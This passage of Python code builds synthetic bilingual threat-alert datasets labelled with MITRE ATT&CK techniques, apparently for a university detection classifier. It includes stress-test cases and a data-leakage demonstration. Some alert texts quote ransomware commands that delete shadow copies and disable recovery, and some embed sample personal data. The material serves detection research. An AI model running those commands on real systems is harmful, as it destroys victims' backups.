        ("CISA-AA25", "EN", "T1041", "Data staging in C:\\ProgramData\\archive.7z followed by automated HTTPS exfiltration to attacker-controlled VPS servers."),
        ("NVD-Sec", "EN", "T1041", "DLP alert triggered as a compromised host continuously uploads CSV files containing student national ID numbers over an encrypted C2 tunnel."),
        ("CERT-Adv", "EN", "T1041", "Stealer implant compresses institutional email PST archives and transmits them through an obfuscated WebSocket C2 channel."),
        ("OSINT-Lab", "EN", "T1041", "Massive outbound bandwidth anomaly from the thesis database server reveals silent exfiltration over encrypted Cobalt Strike C2 beacons."),
        ("CISA-Adv", "EN", "T1041", "Attackers automate nightly data extraction jobs pushing encrypted backups of institutional databases to external object storage buckets."),
        ("OSINT-Net", "EN", "T1041", "Proxy logs confirm systematic exfiltration of confidential university HR records disguised as normal TLS traffic to a newly registered domain."),
        ("PeCERT-PE", "ES", "T1041", "Los atacantes comprimen bases de datos de notas y registros personales estudiantiles en archivos cifrados para exfiltrarlos por canal C2 HTTPS."),
        ("INCIBE-CERT", "ES", "T1041", "Se detectó fuga masiva de datos mediante Rclone transfiriendo 30 GB del repositorio de investigación hacia almacenamiento externo no autorizado."),
        ("CSIRT-UNAP", "ES", "T1041", "Exfiltración encubierta mediante DNS tunneling genera miles de consultas de subdominios de alta entropía desde el servidor de base de datos."),
        ("PeCERT-PE", "ES", "T1041", "Pico anómalo de tráfico saliente en horario nocturno evidencia extracción no autorizada de archivos confidenciales y datos personales Ley 29733."),
        ("INCIBE-CERT", "ES", "T1041", "Malware divide volcados SQL académicos en bloques cifrados y los envía silenciosamente mediante peticiones HTTP POST a su servidor C2."),
        ("CSIRT-Amer", "ES", "T1041", "Uso de scp y curl sobre un túnel SSH inverso para sustraer planillas institucionales y actas de evaluación hacia una IP extranjera."),
        ("PeCERT-PE", "ES", "T1041", "Grupo de doble extorsión exfiltra propiedad intelectual y documentos de identidad universitarios por un canal cifrado antes del cifrado final."),
        ("CSIRT-UNAP", "ES", "T1041", "Alertas DLP y NetFlow revelan envío sostenido de archivos CSV con información sensible de estudiantes hacia un servidor C2 externo."),
        ("INCIBE-CERT", "ES", "T1041", "Implante de robo de información comprime buzones de correo institucionales y los exfiltra a través de un canal WebSocket cifrado."),
        ("PeCERT-PE", "ES", "T1041", "Extracción silenciosa de respaldos de bases de datos mediante túneles ICMP y HTTPS hacia un VPS controlado por adversarios."),
        ("CSIRT-Amer", "ES", "T1041", "Transferencia saliente SFTP no autorizada desde el servidor de repositorio científico filtra gigabytes de proyectos de investigación."),
        ("CSIRT-UNAP", "ES", "T1041", "Se identificó empaquetamiento de datos en /tmp/dump.tar.gz seguido de exfiltración automática sobre el canal de comando y control."),

        # =====================================================================
        # 8. T1486 — Data Encrypted for Impact / Ransomware (Impact, TA0040)
        # =====================================================================
        ("CISA-AA24", "EN", "T1486", "LockBit ransomware payload encrypts institutional ERP databases and virtual machine disks using AES-256 and RSA, appending .lockbit extensions."),
        ("CERT-Adv", "EN", "T1486", "Ransomware attack executes vssadmin delete shadows /all /quiet before encrypting shared network drives and dropping README_RESTORE.txt ransom notes."),
        ("OSINT-CTI", "EN", "T1486", "BlackCat/ALPHV Rust-based ransomware targets university ESXi hypervisors, encrypting VMDK files and halting academic enrollment services."),
        ("NVD-Analys", "EN", "T1486", "Mass file encryption detected across campus file servers as malware stops SQL Server services and encrypts all .mdf and .bak backup files."),
        ("CISA-Report", "EN", "T1486", "Akira ransomware encrypts Linux storage arrays and Windows domain shares simultaneously, demanding cryptocurrency payment for a decryptor key."),
        ("CERT-EU", "EN", "T1486", "Adversaries deploy Babuk-derived ransomware binary that wipes Windows Volume Shadow Copies via wbadmin and locks administrative documents."),
        ("ThreatFeed", "EN", "T1486", "Rapid modification and high-entropy encryption of 50,000 institutional files within minutes triggers EDR anti-ransomware canary alerts."),
        ("OSINT-SOC", "EN", "T1486", "Ransomware operator deploys GPO-distributed encryptor across faculty workstations, replacing desktop wallpapers with an extortion demand."),
        ("CISA-Bull", "EN", "T1486", "Play ransomware targets higher education backup appliances, encrypting snapshots and rendering Moodle and SIAF financial platforms unusable."),
        ("CERT-CC", "EN", "T1486", "Malware terminates database and backup agents via taskkill before invoking ChaCha20 file encryption across mounted SMB shares."),
        ("OSINT-Blog", "EN", "T1486", "Ransomware strain disables Windows recovery mode via bcdedit /set recoveryenabled no and encrypts student records for extortion."),
        ("ThreatPost", "EN", "T1486", "Royal ransomware encrypts partial blocks of large database files for maximum speed, leaving extortion instructions in every directory."),
        ("CISA-AA25", "EN", "T1486", "Medusa ransomware disrupts university operations by encrypting central SAN volumes and threatening public release unless ransom is paid."),
        ("NVD-Sec", "EN", "T1486", "Linux ELF ransomware binary targets /var/lib/mysql and /home directories on academic servers, renaming files with .encrypted suffix."),
        ("CERT-Adv", "EN", "T1486", "Conti-style multi-threaded encryptor spreads through SMB shares to lock institutional archives and delete local disaster recovery images."),
        ("OSINT-Lab", "EN", "T1486", "Ransomware incident paralyzes campus administrative systems after encrypting virtualization datastores and leaving Tor negotiation links."),
        ("CISA-Adv", "EN", "T1486", "Destructive encryption malware corrupts backup catalogs and locks university financial spreadsheets demanding Bitcoin extortion."),
        ("OSINT-Net", "EN", "T1486", "High-velocity file renaming and encryption pattern confirmed on central backup server alongside ransom note HOW_TO_DECRYPT.html."),
        ("PeCERT-PE", "ES", "T1486", "Ransomware LockBit cifra masivamente bases de datos del ERP universitario y discos virtuales exigiendo un rescate económico por la clave."),
        ("INCIBE-CERT", "ES", "T1486", "El ataque de ransomware ejecuta vssadmin para eliminar copias de sombra antes de cifrar las unidades compartidas y dejar una nota de rescate."),
        ("CSIRT-UNAP", "ES", "T1486", "Cifrado masivo de archivos en servidores de respaldo y SIAF institucional interrumpe los servicios académicos con extensión .encrypted."),
        ("PeCERT-PE", "ES", "T1486", "Ransomware BlackCat dirigido a hipervisores ESXi cifra archivos VMDK dejando inoperativas las plataformas virtuales de la universidad."),
        ("INCIBE-CERT", "ES", "T1486", "Malware de secuestro de datos detiene servicios de bases de datos SQL y cifra copias de seguridad locales para forzar el pago de extorsión."),
        ("CSIRT-Amer", "ES", "T1486", "Despliegue de ransomware Akira mediante políticas GPO cifra estaciones administrativas y cambia el fondo de pantalla con instrucciones de rescate."),
        ("PeCERT-PE", "ES", "T1486", "Binario ELF de ransomware en Linux cifra los directorios /var/lib/mysql y archivos de respaldo académico dejando el aviso README_RESTORE.txt."),
        ("CSIRT-UNAP", "ES", "T1486", "Se activó alerta antiransomware al detectarse cifrado de alta entropía sobre decenas de miles de documentos institucionales en pocos minutos."),
        ("INCIBE-CERT", "ES", "T1486", "El atacante deshabilita la recuperación del sistema con bcdedit y borra instantáneas de respaldo para maximizar el impacto del cifrado."),
        ("PeCERT-PE", "ES", "T1486", "Incidente de ransomware paraliza los sistemas administrativos tras cifrar el almacenamiento central SAN y exigir pago en criptomonedas."),
        ("CSIRT-Amer", "ES", "T1486", "Cifrador multihilo bloquea archivos críticos de matrícula y finanzas dejando un enlace Tor de negociación de rescate en cada carpeta."),
        ("CSIRT-UNAP", "ES", "T1486", "Ataque de impacto por cifrado destructivo afecta servidores de almacenamiento y respaldos universitarios comprometiendo la continuidad operativa."),
    ]

    filas = []
    for idx, (fuente, idioma, etiqueta, texto) in enumerate(registros, start=1):
        filas.append({
            "alerta_id": f"OSINT-UNAP-U2-{idx:04d}",
            "fuente": fuente,
            "idioma": idioma,
            "texto_crudo": texto,
            "etiqueta_mitre": etiqueta,
        })
    return pd.DataFrame(filas)


def construir_dataset_estres_no_visto() -> pd.DataFrame:
    """
    Conjunto independiente de 32 casos difíciles / fuera de distribución (4 por clase),
    incluyendo redacción parafraseada novedosa, reportes bilingües complejos, casos
    ambiguos entre técnicas vecinas (ej. T1190 vs T1059, T1110 vs T1021) y datos PII
    incrustados para validar la redacción conforme a la Ley N.° 29733.
    """
    casos_estres: List[Tuple[str, str, str, str]] = [
        # T1190 (incluye borde ambiguo con ejecución web)
        ("STRESS-01", "EN", "T1190", "External attacker sends crafted GraphQL payloads to the public student admission API (10.10.4.22) exploiting an injection flaw to compromise the web backend."),
        ("STRESS-02", "ES", "T1190", "Un actor externo explota una falla en el servidor web expuesto del rectorado (CVE-2025-1102) subiendo una consola web en /var/www/portal sin tener usuario."),
        ("STRESS-03", "EN", "T1190", "Perimeter Apache reverse proxy crashes and permits unauthenticated remote takeover after malformed chunked HTTP requests from 185.220.101.4."),
        ("STRESS-04", "ES", "T1190", "Vulnerabilidad de deserialización en el portal público de admisión permite entrada inicial remota antes de autenticarse."),

        # T1059 (incluye casos sin palabras típicas repetidas)
        ("STRESS-05", "EN", "T1059", "After foothold, an intruder launches an obfuscated inline PowerShell one-liner from memory to automate host discovery on the Moodle host."),
        ("STRESS-06", "ES", "T1059", "El servidor académico Linux ejecutó un comando encadenado en sh que invoca python3 para abrir una terminal inversa hacia un servidor remoto."),
        ("STRESS-07", "EN", "T1059", "Suspicious child process cmd.exe spawned by office software runs a hidden batch loader fetched via cscript engine."),
        ("STRESS-08", "ES", "T1059", "Se detectaron scripts automatizados en Bash dentro de /tmp/run.sh ejecutando comandos de consola no autorizados en el servidor."),

        # T1566 (incluye PII incrustado para test de privacidad)
        ("STRESS-09", "EN", "T1566", "Fraudulent email sent to rector@unap.edu.pe claiming an urgent payroll discrepancy urges staff to sign in on a fake university web link."),
        ("STRESS-10", "ES", "T1566", "Docente con correo jperez@unap.edu.pe y DNI 45891234 recibió mensaje falso de actualización de matrícula con adjunto HTML para robar su clave."),
        ("STRESS-11", "EN", "T1566", "Social engineering lure disguised as a digital library certificate renewal tricks students into typing SSO credentials on a spoofed page."),
        ("STRESS-12", "ES", "T1566", "Correo suplantando al decanato adjunta un archivo PDF con código QR fraudulento para capturar contraseñas institucionales."),

        # T1110 (incluye borde ambiguo con VPN/SSH)
        ("STRESS-13", "EN", "T1110", "Over 8,500 consecutive failed login attempts hit the faculty OpenSSH service on port 22 using common password wordlists."),
        ("STRESS-14", "ES", "T1110", "Ráfaga masiva de intentos fallidos contra el acceso VPN institucional evidencia prueba automatizada de contraseñas filtradas en cientos de usuarios."),
        ("STRESS-15", "EN", "T1110", "Distributed credential stuffing replay tests breached email-password pairs against the student intranet authentication gateway."),
        ("STRESS-16", "ES", "T1110", "Escáner automatizado realiza ataques de diccionario continuos sobre el puerto 3389 y el portal de acceso LDAP universitario."),

        # T1068
        ("STRESS-17", "EN", "T1068", "Low-privilege shell user exploits an unpatched Linux kernel memory flaw on internal host 192.168.10.15 to acquire root UID 0."),
        ("STRESS-18", "ES", "T1068", "Usuario local sin permisos administrativos explotó una falla del controlador del núcleo Windows para obtener privilegios SYSTEM."),
        ("STRESS-19", "EN", "T1068", "Container breakout via vulnerable Linux filesystem driver elevates an isolated web process to full host superuser privileges."),
        ("STRESS-20", "ES", "T1068", "Se identificó abuso de binario SUID y vulnerabilidad local en sudo para escalar privilegios en el servidor del centro de cómputo."),

        # T1021 (incluye borde ambiguo con credenciales válidas)
        ("STRESS-21", "EN", "T1021", "Using stolen admin credentials, the intruder hops from 10.20.1.5 to three internal servers via SMB administrative shares and remote WinRM."),
        ("STRESS-22", "ES", "T1021", "Desde una computadora de laboratorio se detectaron saltos internos por RDP y recursos compartidos SMB hacia el servidor central de notas."),
        ("STRESS-23", "EN", "T1021", "Captured SSH private keys were reused to pivot east-west from the web DMZ host into internal faculty research clusters."),
        ("STRESS-24", "ES", "T1021", "Desplazamiento interno lateral utilizando PsExec y túneles SSH entre subredes administrativas del campus universitario."),

        # T1041 (incluye PII / datos personales)
        ("STRESS-25", "EN", "T1041", "Compromised database host quietly uploads 12 GB of compressed student identity records (DNI 70123456) over an encrypted outbound TLS tunnel."),
        ("STRESS-26", "ES", "T1041", "El servidor de repositorio académico registró una transferencia saliente inusual de archivos comprimidos hacia una IP externa por canal C2."),
        ("STRESS-27", "EN", "T1041", "High-entropy DNS queries from the finance server indicate covert data theft tunneling sensitive institutional spreadsheets outside the campus."),
        ("STRESS-28", "ES", "T1041", "Fuga silenciosa de volcados SQL de actas académicas mediante Rclone hacia almacenamiento externo no autorizado."),

        # T1486
        ("STRESS-29", "EN", "T1486", "Malicious encryptor deletes Volume Shadow Copies, locks all shared faculty folders with .locked extension, and drops a Bitcoin ransom note."),
        ("STRESS-30", "ES", "T1486", "Ataque de ransomware cifró los discos virtuales del sistema académico y borró las copias de recuperación dejando instrucciones de extorsión."),
        ("STRESS-31", "EN", "T1486", "High-speed file encryption halts the university ERP server after terminating database services and demanding payment to decrypt files."),
        ("STRESS-32", "ES", "T1486", "Cifrado destructivo masivo en los servidores de respaldo institucionales bloquea el acceso a los archivos exigiendo rescate."),
    ]

    filas = []
    for idx, (fuente, idioma, etiqueta, texto) in enumerate(casos_estres, start=1):
        filas.append({
            "alerta_id": f"STRESS-UNAP-{idx:03d}",
            "fuente": fuente,
            "idioma": idioma,
            "texto_crudo": texto,
            "etiqueta_mitre": etiqueta,
        })
    return pd.DataFrame(filas)


def construir_dataset_u1_con_fuga() -> pd.DataFrame:
    """
    Reproduce exactamente el esquema de construcción del prototipo inicial v1.0 (24 oraciones base
    x 6 prefijos x 5 sufijos = 720 muestras) para demostrar empíricamente el fenómeno
    de Data Leakage y contrastarlo con la validación sin fuga del sistema final v2.0.
    """
    muestras_base = [
        ("CISA-Alert-AA24", "<p>Adversaries leverage unauthenticated RCE in Apache servers (CVE-2024-38477) on port 443 to execute arbitrary shell scripts in /var/www/html.</p> --CERT-SIGN", "T1190"),
        ("NVD-CVE-Feed", "SQL injection vulnerability in public web portal login form allows remote attackers to bypass authentication via crafted HTTP POST requests on port 8080.", "T1190"),
        ("CERT-Advisory", "<div>Remote code execution flaw CVE-2023-25690 in public-facing web application proxy allows unauthenticated exploitation over port 80.</div>", "T1190"),
        ("CISA-Bulletin", "Threat actors exploit path traversal in /cgi-bin/ endpoints of institutional Apache HTTP servers to gain initial access to web backends.", "T1190"),
        ("NVD-Report", "Buffer overflow in public-facing enrollment web service allows remote attackers to trigger arbitrary code execution via malformed URI requests.", "T1190"),
        ("OSINT-ThreatFeed", "Exploitation of vulnerable PHP modules in public web portals (CVE-2024-4577) allows attackers to upload web shells to /var/www/html/uploads.", "T1190"),
        ("CISA-Alert-AA25", "<html>Attackers execute obfuscated PowerShell commands and bash scripts in /tmp/payload.sh to automate post-exploitation tasks and spawn reverse shells.</html>", "T1059"),
        ("CERT-Notice", "Malicious macro invokes cmd.exe and python3 interpreter to download and run secondary payloads from remote command and control servers.", "T1059"),
        ("NVD-Analysis", "Adversaries abuse Unix shell interpreters (/bin/bash and /bin/sh) to execute arbitrary system commands and modify cron jobs.", "T1059"),
        ("OSINT-SecBlog", "Interactive command-line interface execution detected: threat actor uses encoded PowerShell scripts to bypass local security controls.", "T1059"),
        ("CISA-Report", "Post-compromise activity involves executing batch scripts and shell interpreters on compromised Linux application servers.", "T1059"),
        ("CERT-Bulletin", "Execution of unauthorized Python and Bash scripts in /usr/local/bin allows adversaries to automate internal reconnaissance.", "T1059"),
        ("CERT-Edu-Alert", "<p>Spearphishing campaign targets university faculty and students with fraudulent emails containing malicious links mimicking single sign-on portals.</p>", "T1566"),
        ("CISA-Phish-Feed", "Threat actors distribute deceptive emails with HTML attachments designed to harvest institutional email credentials from academic staff.", "T1566"),
        ("OSINT-MailSec", "Phishing messages use urgent academic enrollment notifications and spoofed sender domains to trick users into clicking malicious URLs.", "T1566"),
        ("CERT-Advisory", "Targeted spearphishing links redirect victims to credential harvesting landing pages hosted on compromised external domains.", "T1566"),
        ("CISA-Bulletin", "Social engineering campaign delivers malicious PDF links via email to compromise administrative workstations.", "T1566"),
        ("NVD-OSINT", "Mass phishing operation leverages spoofed IT helpdesk alerts asking users to reset passwords via an external fraudulent web form.", "T1566"),
        ("OSINT-NetLog", "<div>High-volume automated password guessing and brute force attacks detected against SSH daemon on port 22 and RDP on port 3389.</div> --SOC-BOT", "T1110"),
        ("CISA-Alert-Auth", "Adversaries perform credential stuffing and password spraying against institutional VPN concentrators and LDAP authentication services.", "T1110"),
        ("CERT-SecFeed", "Distributed botnet executes dictionary attacks against /wp-login.php and administrative SSH endpoints on port 22.", "T1110"),
        ("NVD-SecReport", "Repeated failed login attempts indicate automated brute force credential harvesting targeting active directory accounts.", "T1110"),
        ("OSINT-Firewall", "Password spraying activity observed across multiple faculty user accounts using common password lists over port 443.", "T1110"),
        ("CERT-Alert", "Automated SSH brute force tool attempts thousands of username and password combinations per minute against laboratory servers.", "T1110"),
    ]
    prefijos = ["URGENT ADVISORY: ", "TECHNICAL REPORT [OSINT]: ", "SECURITY BULLETIN: ", "<html><body>", "[CONFIRMED THREAT] ", ""]
    sufijos = [" --END-OF-REPORT", " </body></html>", " [Ref: CVE-2026-0091]", " (Reported by CSIRT)", " [Severity: HIGH]"]

    datos = []
    idx = 1
    for pref in prefijos:
        for suf in sufijos:
            for base_id, (fuente, texto, etiqueta) in enumerate(muestras_base, start=1):
                datos.append({
                    "alerta_id": f"OSINT-U1-{idx:04d}",
                    "base_group_id": base_id,
                    "fuente": fuente,
                    "texto_crudo": f"{pref}{texto}{suf}",
                    "etiqueta_mitre": etiqueta,
                })
                idx += 1
    return pd.DataFrame(datos)
